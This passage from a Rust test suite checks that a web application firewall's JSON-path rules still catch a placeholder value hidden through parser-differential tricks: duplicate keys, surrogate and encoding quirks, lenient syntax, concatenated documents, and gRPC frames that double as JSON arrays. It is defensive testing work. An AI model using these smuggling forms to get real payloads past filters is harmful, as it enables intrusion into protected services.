        br#"{"user":{"bio":"ordinary","bio":"forbidden-canary"}}"#,
        br#"{"user":{"bio":"forbidden-canary","bio":"ordinary"}}"#,
    ] {
        let (result, ctx) = scan_body_with_content_type(&plugin, "application/json", body).await;
        assert!(
            json_path_rule_hit(&result, &ctx),
            "{} must be enforced",
            String::from_utf8_lossy(body)
        );
    }

    // Duplicates nested inside an array are collapsed per reading too.
    let plugin = container_json_path_waf("items", "equals", r#"[{"k":"forbidden-canary"}]"#, &[]);
    for body in [
        br#"{"items":[{"k":"ordinary","k":"forbidden-canary"}]}"#.as_slice(),
        br#"{"items":[{"k":"forbidden-canary","k":"ordinary"}]}"#,
    ] {
        let (result, ctx) = scan_body_with_content_type(&plugin, "application/json", body).await;
        assert!(
            json_path_rule_hit(&result, &ctx),
            "{} must be enforced",
            String::from_utf8_lossy(body)
        );
    }

    // A false-positive filter is evaluated per reading: a benign duplicate
    // cannot suppress the reading that carries the forbidden value.
    let plugin = container_json_path_waf("user", "contains", "forbidden-canary", &["ordinary"]);
    for body in [
        br#"{"user":{"bio":"ordinary","bio":"forbidden-canary"}}"#.as_slice(),
        br#"{"user":{"bio":"forbidden-canary","bio":"ordinary"}}"#,
    ] {
        let (result, ctx) = scan_body_with_content_type(&plugin, "application/json", body).await;
        assert!(
            json_path_rule_hit(&result, &ctx),
            "{} must be enforced",
            String::from_utf8_lossy(body)
        );
    }
    // Control: the filter still suppresses a single reading it matches.
    let (result, _) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"user":{"bio":"forbidden-canary, ordinary"}}"#,
    )
    .await;
    assert!(matches!(result, PluginResult::Continue));
}

#[tokio::test]
async fn body_json_path_rule_inspects_every_duplicate_member() {
    let plugin = enforcing_json_path_waf(false);
    let forbidden_bodies: [&[u8]; 6] = [
        // Duplicate leaf, forbidden first (what a first-wins backend reads).
        br#"{"user":{"bio":"forbidden-canary","bio":"ordinary"}}"#,
        // Duplicate leaf, forbidden last.
        br#"{"user":{"bio":"ordinary","bio":"forbidden-canary"}}"#,
        // Duplicate enclosing object, both orders.
        br#"{"user":{"bio":"forbidden-canary"},"user":{"bio":"ordinary"}}"#,
        br#"{"user":{"bio":"ordinary"},"user":{"bio":"forbidden-canary"}}"#,
        // An escaped spelling of a member name is the same member.
        br#"{"user":{"b\u0069o":"forbidden-canary","bio":"ordinary"}}"#,
        br#"{"u\u0073er":{"bio":"forbidden-canary"},"user":{"bio":"ordinary"}}"#,
    ];
    for body in forbidden_bodies {
        let (result, ctx) = scan_body_with_content_type(&plugin, "application/json", body).await;
        assert!(
            json_path_rule_hit(&result, &ctx),
            "{} must be enforced",
            String::from_utf8_lossy(body)
        );
    }

    // A wide-charset view gets the same duplicate-aware inspection.
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/json; charset=utf-16le",
        &encode_utf16(
            r#"{"user":{"bio":"forbidden-canary"},"user":{"bio":"ordinary"}}"#,
            false,
        ),
    )
    .await;
    assert!(json_path_rule_hit(&result, &ctx));

    // Duplicates alone are not a hit: only a selected value can match.
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"user":{"bio":"ordinary","bio":"also ordinary"},"user":{"bio":"fine"}}"#,
    )
    .await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
}

async fn assert_json_path_verdicts(
    plugin: &Waf,
    content_type: &str,
    forbidden: &[Vec<u8>],
    benign: &[Vec<u8>],
) {
    for body in forbidden {
        let (result, ctx) = scan_body_with_content_type(plugin, content_type, body).await;
        assert!(
            json_path_rule_hit(&result, &ctx),
            "{content_type} {:?} must be enforced",
            String::from_utf8_lossy(body)
        );
    }
    for body in benign {
        let (result, ctx) = scan_body_with_content_type(plugin, content_type, body).await;
        assert!(
            matches!(result, PluginResult::Continue),
            "{content_type} {:?} must pass",
            String::from_utf8_lossy(body)
        );
        assert!(!ctx.metadata.contains_key("waf.rule_hits"));
    }
}

#[tokio::test]
async fn body_json_path_rule_inspects_bodies_with_unpaired_surrogate_escapes() {
    // `serde_json` refuses a `\u` escape naming an unpaired surrogate, while
    // `JSON.parse`, `json.loads`, Jackson and Go accept it. One such string
    // anywhere in the body must not hide the rest of the document.
    let plugin = enforcing_json_path_waf(false);
    let forbidden: Vec<Vec<u8>> = [
        // Lone high surrogate.
        br#"{"pad":"\ud800","user":{"bio":"forbidden-canary"}}"#.as_slice(),
        // Lone low surrogate.
        br#"{"pad":"\udc00","user":{"bio":"forbidden-canary"}}"#,
        // Reversed pair: a low then a high surrogate, both unpaired.
        br#"{"pad":"\udc00\ud800","user":{"bio":"forbidden-canary"}}"#,
        // High surrogate followed by a non-surrogate escape (uppercase hex).
        br#"{"pad":"\uD800\u0041","user":{"bio":"forbidden-canary"}}"#,
        // High surrogate closing a string after the selected value.
        br#"{"user":{"bio":"forbidden-canary"},"pad":"x\uDBFF"}"#,
        // A valid pair stays a pair; the trailing high surrogate is unpaired.
        br#"{"pad":"\ud83d\ude00\ud83d","user":{"bio":"forbidden-canary"}}"#,
        // In a member name and inside the selected value itself.
        br#"{"\ud800":1,"user":{"bio":"\udfffforbidden-canary"}}"#,
        // An escaped backslash followed by a real unpaired escape.
        br#"{"pad":"\\\ud800","user":{"bio":"forbidden-canary"}}"#,
        // Control: a valid pair was already accepted by the strict parse.
        br#"{"pad":"\ud83d\ude00","user":{"bio":"forbidden-canary"}}"#,
        // Duplicated members are still all inspected on the lenient reading.
        br#"{"user":{"bio":"forbidden-canary"},"user":{"bio":"ordinary"},"pad":"\udc00"}"#,
        br#"{"user":{"bio":"ordinary"},"user":{"bio":"forbidden-canary"},"pad":"\ud800"}"#,
        br#"{"user":{"bio":"forbidden-canary\ud800","bio":"ordinary"}}"#,
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect();
    let benign: Vec<Vec<u8>> = [
        br#"{"pad":"\ud800","user":{"bio":"ordinary"}}"#.as_slice(),
        br#"{"pad":"\udc00\ud800","user":{"bio":"ordinary"},"user":{"bio":"fine"}}"#,
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect();
    assert_json_path_verdicts(&plugin, "application/json", &forbidden, &benign).await;

    // A UTF-8 byte-order mark and every UTF-16 / UTF-32 view get the same
    // lenient reading: the escape is still ASCII text after transcoding.
    let with_utf8_bom = |body: &Vec<u8>| with_bom(&[0xEF, 0xBB, 0xBF], body);
    assert_json_path_verdicts(
        &plugin,
        "application/json",
        &forbidden.iter().map(with_utf8_bom).collect::<Vec<_>>(),
        &benign.iter().map(with_utf8_bom).collect::<Vec<_>>(),
    )
    .await;
    let as_text = |body: &Vec<u8>| String::from_utf8(body.clone()).unwrap();
    let wide: [(&str, BodyEncoder); 3] = [
        ("application/json; charset=utf-16le", |t| {
            encode_utf16(t, false)
        }),
        ("application/json", |t| {
            with_bom(UTF16_LE_BOM, &encode_utf16(t, false))
        }),
        ("application/json; charset=utf-32be", |t| {
            encode_utf32(t, true)
        }),
    ];
    for (content_type, encode) in wide {
        assert_json_path_verdicts(
            &plugin,
            content_type,
            &forbidden
                .iter()
                .map(|body| encode(&as_text(body)))
                .collect::<Vec<_>>(),
            &benign
                .iter()
                .map(|body| encode(&as_text(body)))
                .collect::<Vec<_>>(),
        )
        .await;
    }
}

#[tokio::test]
async fn body_json_path_lenient_reading_keeps_escaped_backslashes_literal() {
    // `\\ud800` is an escaped backslash followed by the literal text `ud800`,
    // not a surrogate escape: the lenient reading forced by the unpaired
    // escape in `pad` must leave it alone.
    let plugin = container_json_path_waf("user.bio", "equals", r"\ud800 forbidden-canary", &[]);
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"user":{"bio":"\\ud800 forbidden-canary"},"pad":"\ud800"}"#,
    )
    .await;
    assert!(json_path_rule_hit(&result, &ctx));

    // A real unpaired escape in the value decodes to U+FFFD, so the same
    // `equals` rule does not see the literal escape text.
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"user":{"bio":"\ud800 forbidden-canary"}}"#,
    )
    .await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
    let plugin = container_json_path_waf("user.bio", "equals", "\u{FFFD} forbidden-canary", &[]);
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"user":{"bio":"\ud800 forbidden-canary"}}"#,
    )
    .await;
    assert!(json_path_rule_hit(&result, &ctx));
}

#[tokio::test]
async fn body_json_path_rule_inspects_bodies_with_invalid_utf8_strings() {
    // `serde_json` refuses invalid UTF-8 inside a string, while Go
    // `encoding/json` and `TextDecoder`-based readers substitute U+FFFD and
    // keep parsing.
    let plugin = enforcing_json_path_waf(false);
    let forbidden: Vec<Vec<u8>> = [
        b"{\"pad\":\"\xff\",\"user\":{\"bio\":\"forbidden-canary\"}}".as_slice(),
        // An overlong `/` and a UTF-8-encoded surrogate (CESU-8).
        b"{\"pad\":\"\xc0\xaf\xed\xa0\x80\",\"user\":{\"bio\":\"forbidden-canary\"}}",
        // Inside the selected value, combined with an unpaired escape.
        b"{\"user\":{\"bio\":\"\xfeforbidden-canary\"},\"pad\":\"\\ud800\"}",
        // Duplicated members on the lenient reading.
        b"{\"user\":{\"bio\":\"forbidden-canary\"},\"user\":{\"bio\":\"ordinary\"},\"p\xff\":1}",
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect();
    let benign: Vec<Vec<u8>> = [b"{\"pad\":\"\xff\",\"user\":{\"bio\":\"ordinary\"}}".as_slice()]
        .iter()
        .map(|body| body.to_vec())
        .collect();
    assert_json_path_verdicts(&plugin, "application/json", &forbidden, &benign).await;
}

/// JSON documents `serde_json` refuses even on the lenient reading, while
/// common backend parsers accept them (`json.loads` takes `NaN`, `Infinity`
/// and `1e400`; Jackson stops after the first document and allows a nesting
/// depth far past 128; JSON5-style readers take comments and trailing commas).
/// Every one carries only the benign `ordinary` value at `user.bio`.
fn json_documents_the_parser_refuses() -> Vec<String> {
    let deep = format!("{}{}", "[".repeat(200), "]".repeat(200));
    vec![
        r#"{"user":{"bio":"ordinary"},"n":1e400}"#.to_string(),
        r#"{"user":{"bio":"ordinary"},"n":-1e999}"#.to_string(),
        format!(r#"{{"user":{{"bio":"ordinary"}},"pad":{deep}}}"#),
        format!(r#"{{"pad":{deep},"user":{{"bio":"ordinary"}}}}"#),
        r#"{"user":{"bio":"ordinary"},"n":NaN}"#.to_string(),
        r#"[NaN,{"user":{"bio":"ordinary"}}]"#.to_string(),
        r#"[Infinity,{"user":{"bio":"ordinary"}}]"#.to_string(),
        r#"{"user":{"bio":"ordinary"},}"#.to_string(),
        r#"{/* c */"user":{"bio":"ordinary"}}"#.to_string(),
        r#"[// c
{"user":{"bio":"ordinary"}}]"#
            .to_string(),
        r#"{'user':{'bio':'ordinary'}}"#.to_string(),
        "  \r\n\t{\"user\":{\"bio\":\"ordinary\"},\"n\":1e400}".to_string(),
        // An unpaired surrogate (repaired by the lenient reading) does not
        // rescue a document that is refused for another reason.
        r#"{"pad":"\ud800","user":{"bio":"ordinary"},"n":1e400}"#.to_string(),
        // Openings only a lenient parser reads, with nothing else refused:
        // leading comments, JavaScript / JSON5 whitespace (VT, FF, NBSP,
        // a non-leading U+FEFF), an unquoted member name, the `)]}'`
        // anti-XSSI prefix, `+` / `.` numbers, and a NUL Json.NET skips.
        r#"/* c */{"user":{"bio":"ordinary"}}"#.to_string(),
        "// c\n[{\"user\":{\"bio\":\"ordinary\"}}]".to_string(),
        "\u{0B}{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        "\u{0C}{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        "\u{A0}{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        "{\u{FEFF}\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        r#"{user:{bio:"ordinary"}}"#.to_string(),
        "{ $user : {\"bio\":\"ordinary\"}}".to_string(),
        ")]}'\n{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        ")]}',\n[{\"user\":{\"bio\":\"ordinary\"}}]".to_string(),
        r#"[+1,{"user":{"bio":"ordinary"}}]"#.to_string(),
        r#"[.5,{"user":{"bio":"ordinary"}}]"#.to_string(),
        "[\u{0}{\"user\":{\"bio\":\"ordinary\"}}]".to_string(),
        // The same skippable forms where they compose: Unicode whitespace
        // after a leading literal, a line comment ended by U+2028 / U+2029,
        // whitespace or a comment before the anti-XSSI prefix.
        "[true\u{A0},{\"user\":{\"bio\":\"ordinary\"}}]".to_string(),
        "[null\u{FEFF},{\"user\":{\"bio\":\"ordinary\"}}]".to_string(),
        "// c\u{2028}{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        "// c\u{2029}{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        " )]}'\n{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        "/* c */)]}'\n{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        // Gson-lenient names, values, separators and comments.
        r#"{1:0,"user":{"bio":"ordinary"}}"#.to_string(),
        r#"{x-y:0,"user":{"bio":"ordinary"}}"#.to_string(),
        r#"{user={"bio":"ordinary"}}"#.to_string(),
        r#"[foo,{"user":{"bio":"ordinary"}}]"#.to_string(),
        r#"[foo;{"user":{"bio":"ordinary"}}]"#.to_string(),
        "# c\n{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        // A refused container later in a sequence, its first member behind
        // a long run of whitespace: the whole run is skipped before judging.
        format!(
            "null\n{{{}\"user\":{{\"bio\":\"ordinary\"}},\"n\":NaN}}",
            " ".repeat(200)
        ),
        format!(
            "null\n[{}{{\"user\":{{\"bio\":\"ordinary\"}}}},NaN]",
            " ".repeat(200)
        ),
        // Java / .NET whitespace: a record separator and NEL.
        "\u{1E}{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
        "\u{85}{\"user\":{\"bio\":\"ordinary\"}}".to_string(),
    ]
}

#[tokio::test]
async fn body_json_path_rule_fails_closed_on_json_the_parser_refuses() {
    // No path can be evaluated on these readings, so leaving them uninspected
    // would let one such token switch every JSON-path rule off while the
    // backend reads `user.bio`. The applicable rule records a hit instead.
    let plugin = enforcing_json_path_waf(false);
    let refused = json_documents_the_parser_refuses();
    let as_bytes: Vec<Vec<u8>> = refused
        .iter()
        .map(|body| body.as_bytes().to_vec())
        .collect();
    assert_json_path_verdicts(&plugin, "application/json", &as_bytes, &[]).await;
    // The declared content type plays no part: a backend that parses the raw
    // body regardless of its label reads these too.
    assert_json_path_verdicts(&plugin, "text/plain", &as_bytes, &[]).await;
    let with_utf8_bom: Vec<Vec<u8>> = as_bytes
        .iter()
        .map(|body| with_bom(&[0xEF, 0xBB, 0xBF], body))
        .collect();
    assert_json_path_verdicts(&plugin, "application/json", &with_utf8_bom, &[]).await;

    // Each UTF-16 / UTF-32 reading is judged the same way.
    let wide: [(&str, BodyEncoder); 6] = [
        ("application/json; charset=utf-16le", |t| {
            encode_utf16(t, false)
        }),
        ("application/json; charset=utf-16be", |t| {
            encode_utf16(t, true)
        }),
        ("application/json", |t| {
            with_bom(UTF16_LE_BOM, &encode_utf16(t, false))
        }),
        ("application/json", |t| encode_utf16(t, true)),
        ("application/json; charset=utf-32be", |t| {
            encode_utf32(t, true)
        }),
        ("application/json", |t| {
            with_bom(UTF32_LE_BOM, &encode_utf32(t, false))
        }),
    ];
    for (content_type, encode) in wide {
        let encoded: Vec<Vec<u8>> = refused.iter().map(|body| encode(body)).collect();
        assert_json_path_verdicts(&plugin, content_type, &encoded, &[]).await;
    }
}

#[tokio::test]
async fn body_json_path_refused_json_is_decided_like_a_rule_match() {
    // A refused reading is a hit on the rule, so a monitoring instance only
    // observes it and the request continues.
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-JSON-CANARY",
            "category": "custom",
            "severity": "high",
            "target": { "type": "body_json_path", "path": "user.bio" },
            "match_kind": "contains",
            "pattern": "forbidden-canary",
            "action": "enforce"
        }]
    }))
    .unwrap();
    for body in json_documents_the_parser_refuses() {
        let (result, ctx) =
            scan_body_with_content_type(&plugin, "application/json", body.as_bytes()).await;
        assert!(matches!(result, PluginResult::Continue), "{body:?}");
        assert_eq!(
            ctx.metadata.get("waf.rule_hits").map(String::as_str),
            Some("CUSTOM-JSON-CANARY"),
            "{body:?} must be observed"
        );
    }

    // `conditions` still scope the rule: out of scope, nothing is recorded.
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-JSON-CANARY",
            "category": "custom",
            "severity": "high",
            "target": { "type": "body_json_path", "path": "user.bio" },
            "match_kind": "contains",
            "pattern": "forbidden-canary",
            "action": "enforce",
            "conditions": { "paths": ["/admin"] }
        }]
    }))
    .unwrap();
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"user":{"bio":"ordinary"},"n":1e400}"#,
    )
    .await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
}

/// Text that is not a JSON document and does not open like one.
fn bodies_that_do_not_open_like_json() -> Vec<Vec<u8>> {
    [
        b"user.bio=forbidden-canary".as_slice(),
        b"[INFO] forbidden-canary",
        b"[Note] see {\"user\":{\"bio\":\"ordinary\"}}",
        b"[true-story] hello",
        b"[nullify it] hello",
        b"{{user.bio}} forbidden-canary",
        b"{not json",
        b"<user><bio>forbidden-canary</bio></user>",
        b"forbidden-canary",
        b"true story",
        b"1 item",
        b"null and void",
        b"[",
        b"{",
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect()
}

#[tokio::test]
async fn body_json_path_rule_ignores_bodies_that_do_not_open_like_json() {
    // A body that is not declared JSON is judged only when a reading opens
    // like a JSON object or array; other bodies have nothing for a JSON-path
    // rule to select and pass as before.
    let plugin = enforcing_json_path_waf(false);
    let not_json = bodies_that_do_not_open_like_json();
    for content_type in [
        "text/plain",
        "application/x-www-form-urlencoded",
        "application/xml",
    ] {
        assert_json_path_verdicts(&plugin, content_type, &[], &not_json).await;
    }

    // Declared JSON needs no sniff: the backend is told the body is JSON, so
    // a body no reading of which parses fails closed.
    for content_type in [
        "application/json",
        "application/vnd.api+json; charset=utf-8",
        "text/json",
    ] {
        assert_json_path_verdicts(&plugin, content_type, &not_json, &[]).await;
    }

    // Blank bodies and lone scalars (which no non-empty path can select)
    // pass under any declaration, and so do the raw bytes of a UTF-16 /
    // UTF-32 document whose transcoded reading is clean.
    let benign_document = r#"{"user":{"bio":"ordinary"}}"#;
    let always_benign: Vec<Vec<u8>> = vec![
        b"".to_vec(),
        b"   \r\n".to_vec(),
        b"42".to_vec(),
        b"null".to_vec(),
        b"\"forbidden-canary\"".to_vec(),
        encode_utf16(benign_document, false),
        encode_utf16(benign_document, true),
        encode_utf32(benign_document, false),
        encode_utf32(benign_document, true),
        with_bom(UTF16_LE_BOM, &encode_utf16(benign_document, false)),
        with_bom(UTF32_LE_BOM, &encode_utf32(benign_document, false)),
        with_bom(UTF32_BE_BOM, &encode_utf32(benign_document, true)),
    ];
    for content_type in ["application/json", "text/plain"] {
        assert_json_path_verdicts(&plugin, content_type, &[], &always_benign).await;
    }
}

/// One RPC envelope: a flags byte, a 4-byte big-endian length, the message.
fn rpc_frame(flags: u8, message: &[u8]) -> Vec<u8> {
    let mut frame = vec![flags];
    frame.extend_from_slice(&u32::try_from(message.len()).unwrap().to_be_bytes());
    frame.extend_from_slice(message);
    frame
}

#[tokio::test]
async fn body_json_path_reads_framed_rpc_streams_as_their_messages() {
    // A body that parses as a gRPC / gRPC-Web / Connect stream is read as its
    // messages, as an RPC backend reads it. The benign message is 32 bytes,
    // an ASCII space as the length's low byte, so the envelopes' NUL-skipping
    // reading is ` {...}`: it must not by itself fail a legitimate stream
    // closed, and it must not hide a message from the rules.
    let plugin = enforcing_json_path_waf(false);
    let benign = br#"{"user":{"bio":"ordinary-1234"}}"#;
    assert_eq!(benign.len(), 32);
    let forbidden = br#"{"user":{"bio":"forbidden-canary"}}"#;
    for (content_type, end_flags) in [
        ("application/grpc+json", 0x00),
        ("application/grpc-web+json", 0x00),
        ("application/connect+json", 0x02),
    ] {
        let mut clean = rpc_frame(0x00, benign);
        clean.extend(rpc_frame(0x00, benign));
        clean.extend(rpc_frame(end_flags, b"{}"));
        let mut hidden = rpc_frame(0x00, benign);
        hidden.extend(rpc_frame(0x00, forbidden));
        let refused = rpc_frame(0x00, br#"{"user":{"bio":"ordinary"},"n":1e400}"#);
        let mut after_empty = rpc_frame(0x00, b"");
        after_empty.extend(rpc_frame(0x00, b"[\0{\"user\":{\"bio\":\"ordinary\"}}]"));
        // A compressed message is decoded by the backend but not by the WAF,
        // so it fails closed rather than passing unread.
        let mut compressed = rpc_frame(0x00, benign);
        compressed.extend(rpc_frame(0x01, b"\x1f\x8b\x08\x00compressed"));
        assert_json_path_verdicts(
            &plugin,
            content_type,
            &[hidden, refused, after_empty, compressed],
            &[clean, Vec::new()],
        )
        .await;
    }

    // gRPC-Web text is base64 of the same envelopes, one or more padded
    // flushes: its messages are read the same way.
    use base64::Engine;
    use base64::engine::general_purpose::STANDARD as BASE64;
    let text = |frames: &[Vec<u8>]| -> Vec<u8> {
        frames
            .iter()
            .map(|frame| BASE64.encode(frame))
            .collect::<String>()
            .into_bytes()
    };
    assert_json_path_verdicts(
        &plugin,
        "application/grpc-web-text+json",
        &[
            text(&[rpc_frame(0x00, benign), rpc_frame(0x00, forbidden)]),
            text(&[rpc_frame(0x01, b"\x1f\x8b\x08\x00compressed")]),
        ],
        &[text(&[rpc_frame(0x00, benign), rpc_frame(0x00, benign)])],
    )
    .await;

    // The media type and the framing are client-controlled and say nothing
    // about the backend. These two valid envelopes are also, once their
    // NULs are skipped as Json.NET does, the array
    // `[{"user":{"bio":"forbidden-canary"}} ... ]`: a REST backend behind an
    // `application/*+json` formatter reads `0.user.bio`.
    let plugin_at_index =
        container_json_path_waf("0.user.bio", "contains", "forbidden-canary", &[]);
    let mut first = forbidden.to_vec();
    first.resize(91, b' ');
    let mut smuggled = rpc_frame(0x00, &first);
    smuggled.extend(rpc_frame(0x00, &[b' '; 93]));
    assert_eq!(smuggled[4], b'[');
    assert_eq!(smuggled[5 + 91 + 4], b']');
    // The same with a trailing comma supplied by a third envelope's length
    // (44, `,`): the NUL-skipping reading is an array Json.NET accepts and
    // `serde_json` refuses, so it fails closed instead of being outweighed by
    // the messages that parse.
    let mut trailing_comma = rpc_frame(0x00, &first);
    trailing_comma.extend(rpc_frame(0x00, &[b' '; 44]));
    trailing_comma.extend(rpc_frame(0x00, &[b' '; 93]));
    assert_eq!(trailing_comma[5 + 91 + 4], b',');
    let mut genuine = rpc_frame(0x00, benign);
    genuine.extend(rpc_frame(0x00, benign));
    for content_type in ["application/connect+json", "application/grpc+json"] {
        assert_json_path_verdicts(
            &plugin_at_index,
            content_type,
            &[smuggled.clone(), trailing_comma.clone()],
            std::slice::from_ref(&genuine),
        )
        .await;
    }

    // A look-alike media type, or an exact one whose body is not a valid
    // stream, is an ordinary body: Json.NET behind an `application/*+json`
    // formatter reads this NUL-separated array.
    let nul_array = b"[\0{\"user\":{\"bio\":\"forbidden-canary\"}}]".to_vec();
    let mut overrun = rpc_frame(0x00, benign);
    overrun.truncate(overrun.len() - 1);
    for content_type in [
        "application/grpcfake+json",
        "application/grpc-website+json",
        "application/connectx+json",
        "application/grpc+json",
        "application/grpc-web+json",
        "application/grpc-web-text+json",
        "application/connect+json",
    ] {
        assert_json_path_verdicts(
            &plugin,
            content_type,
            &[nul_array.clone(), overrun.clone()],
            &[],
        )
        .await;
    }
}

#[tokio::test]
async fn body_json_path_rule_inspects_every_document_of_a_sequence() {
    // Whitespace-separated documents (NDJSON, a leading scalar followed by an
    // object, or a document followed by another that a first-value reader
    // stops before) are all inspected.
    let plugin = enforcing_json_path_waf(false);
    let forbidden: Vec<Vec<u8>> = [
        b"{\"user\":{\"bio\":\"ordinary\"}}\n{\"user\":{\"bio\":\"forbidden-canary\"}}\n"
            .as_slice(),
        b"{\"user\":{\"bio\":\"forbidden-canary\"}}\n{\"user\":{\"bio\":\"ordinary\"}}",
        b"{\"user\":{\"bio\":\"forbidden-canary\"}}{\"user\":{\"bio\":\"ordinary\"}}",
        b"[1] {\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"{\"pad\":\"\\ud800\"}\r\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        // A leading scalar of every kind.
        b"null\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"true {\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"false\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"1\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"-2.5e3 {\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"\"s\"\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        // One refused document makes the whole sequence refused, including
        // after a leading scalar: the reading stopped at a JSON object.
        b"{\"user\":{\"bio\":\"ordinary\"}}\n{\"n\":1e400}",
        b"1\n{\"user\":{\"bio\":\"ordinary\"},\"n\":1e400}",
        b"null [NaN, {\"user\":{\"bio\":\"ordinary\"}}]",
        // Documents read before a refused one are still inspected, and
        // reading resumes on the next line after one, as a line-by-line
        // consumer does.
        b"null\n{\"user\":{\"bio\":\"forbidden-canary\"}}\nNaN",
        b"null\n{\"user\":{\"bio\":\"forbidden-canary\"}}\ngarbage\n",
        b"null\nNaN\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"null\n1e400\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"NaN\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"garbage\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"{\"user\":{\"bio\":\"ordinary\"}}\n{\"n\":1e400}\n{\"user\":{\"bio\":\"forbidden-canary\"}}",
        // Reading resumes at the next token or container after a refused
        // value, not at the next line: whitespace (any of it) separates
        // documents, and a string that swallowed a line break does not hide
        // the line after it.
        b"null NaN {\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"NaN {\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"1e400 {\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"null\rNaN\r{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"\"a\nb\" {\"user\":{\"bio\":\"forbidden-canary\"}}",
        // A container embedded in text, and one inside a refused container,
        // are read too.
        b"[INFO] {\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"note: {\"user\":{\"bio\":\"forbidden-canary\"}} end",
        b"null [NaN, {\"user\":{\"bio\":\"forbidden-canary\"}}]",
        b"{\"user\":{\"bio\":\"forbidden-canary\"}} trailing",
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect();
    let benign: Vec<Vec<u8>> = [
        b"{\"user\":{\"bio\":\"ordinary\"}}\n{\"user\":{\"bio\":\"fine\"}}\n".as_slice(),
        b"{\"user\":{\"bio\":\"ordinary\"}}{\"other\":1}",
        b"{\"user\":{\"bio\":\"ordinary\"}}  \n  ",
        b"null\n{\"user\":{\"bio\":\"ordinary\"}}",
        b"1 2 3",
        b"\"a\" \"b\"",
        b"true\nfalse\nnull",
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect();
    for content_type in ["application/json", "text/plain"] {
        assert_json_path_verdicts(&plugin, content_type, &forbidden, &benign).await;
    }
    let encoded = |bodies: &[Vec<u8>]| -> Vec<Vec<u8>> {
        bodies
            .iter()
            .map(|body| encode_utf16(std::str::from_utf8(body).unwrap(), false))
            .collect()
    };
    assert_json_path_verdicts(
        &plugin,
        "application/json; charset=utf-16le",
        &encoded(&forbidden[..]),
        &encoded(&benign[..]),
    )
    .await;
}

#[tokio::test]
async fn body_json_path_recovery_keeps_a_container_the_refused_token_ran_into() {
    // `serde_json` rejects `tru` only once it has consumed the `{` after it;
    // a lenient sequence reader (Gson `JsonStreamParser`) reads the unquoted
    // `tru` and then that object. Recovery must start the next document at
    // the consumed `{`, not after it.
    let plugin = enforcing_json_path_waf(false);
    let forbidden: Vec<Vec<u8>> = [
        b"tru{\"user\":{\"bio\":\"forbidden-canary\"}}".as_slice(),
        b"nu{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"fals{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"NaN{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"1e400{\"user\":{\"bio\":\"forbidden-canary\"}}",
        b"null tru{\"user\":{\"bio\":\"forbidden-canary\"}}",
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect();
    let benign: Vec<Vec<u8>> = [
        b"tru{\"user\":{\"bio\":\"ordinary\"}}".as_slice(),
        b"NaN{\"user\":{\"bio\":\"ordinary\"}}",
    ]
    .iter()
    .map(|body| body.to_vec())
    .collect();
    assert_json_path_verdicts(&plugin, "text/plain", &forbidden, &benign).await;
    // Under a JSON declaration nothing here reads completely: fail closed.
    assert_json_path_verdicts(&plugin, "application/json", &forbidden, &[]).await;
    assert_json_path_verdicts(&plugin, "application/json", &benign, &[]).await;

    // The same for an array, with the path into it.
    let plugin = container_json_path_waf("0.user.bio", "contains", "forbidden-canary", &[]);
    assert_json_path_verdicts(
        &plugin,
        "text/plain",
        &[b"tru[{\"user\":{\"bio\":\"forbidden-canary\"}}]".to_vec()],
        &[b"tru[{\"user\":{\"bio\":\"ordinary\"}}]".to_vec()],
    )
    .await;
}

#[tokio::test]
async fn body_json_path_sniffed_utf16_reading_does_not_vouch_for_the_raw_bytes() {
    // Without a declared wide charset or BOM, a backend defaults to UTF-8. A
    // NUL-skipping one (Json.NET) then reads the raw bytes with their NULs
    // skipped — here `[{"x":"", "user":{"bio":…},"y":""}]` — while the
